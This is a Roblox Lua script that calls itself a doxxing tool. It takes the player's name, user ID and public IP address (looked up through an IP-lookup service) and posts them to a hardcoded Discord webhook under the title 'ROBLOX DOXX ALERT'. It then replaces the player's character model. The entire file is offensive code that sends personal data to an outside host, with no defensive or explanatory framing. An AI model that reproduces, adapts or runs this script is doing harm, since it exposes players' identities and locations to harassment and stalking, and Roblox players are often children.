local Players = game:GetService("Players")
local HttpService = game:GetService("HttpService")
local player = Players.LocalPlayer

local WebhookURL = "https://discord.com/api/webhooks/1578115133434237077/l563IDYHyvv4GqjUfe3ztbW9PX1uwDkG67fpYqx3Abm0HhiShkAPkMubyRfyu-BPvOkw"

-- 1. Function to Get IP (Handles errors)
local function getIP()
    local success, result = pcall(function()
    return HttpService:GetAsync("https://api.ipify.org?format=json")
    end)
  
    if success and result then
    local json = HttpService:JSONDecode(result)
    return json.ip
    else
    return "Error/Fetch Failed"
    end
end

-- 2. Function to Send to Discord (Fixed formatting)
local function sendToDiscord(user, uid, ip)
    local embedData = {
    title = "⚠️ ROBLOX DOXX ALERT ⚠️",
    description = "**Data captured successfully.**",
    color = 15742959, -- Red
    fields = {
    { name = "Player Name", value = user, inline = true },
    { name = "Player ID", value = tostring(uid), inline = true },
    { name = "Public IP", value = string.format("%s", ip), inline = false }
   },
    footer = { text = "System: Roblox Exploit" },
    timestamp = os.date("!%Y-%m-%dT%H:%M:%S")
  }

    local payload = {
    username = "Doxxed Bot",
    embeds = { embedData }
  }

    pcall(function()
    HttpService:PostAsync(WebhookURL, HttpService:JSONEncode(payload))
    end)
end

-- 3. Execution
print("------------------------------------------------------")
print("  DOXXING SCRIPT INITIALIZED")
print("  Target: ".. player.Name)
print("------------------------------------------------------")

-- Get Data
local ip = getIP()
print("IP Address Found: ".. ip)

-- Send to Discord
sendToDiscord(player.Name, player.UserId, ip)
print("Data successfully sent to Discord!")

-- 4. Visual Proof (GUI replacement)
-- Uses game:GetObjects (Fixed from previous version) to spawn a new character
local charModel = nil
local successChar, model = pcall(function()
    -- Clone a generic character to prove the script ran
    return game:GetObjects("rbxassetid://909696453")[1]:Clone() 
end)

if successChar and model then
    model.Parent = workspace
    model.Humanoid.Health = 1 -- Just in case
  
    -- Assign model to player so they see the change
    player.Character = model
    print("Visual Proof: Character Changed.")
else
    print("Visual Proof failed (Asset not found or permission denied).")
end

print("------------------------------------------------------")
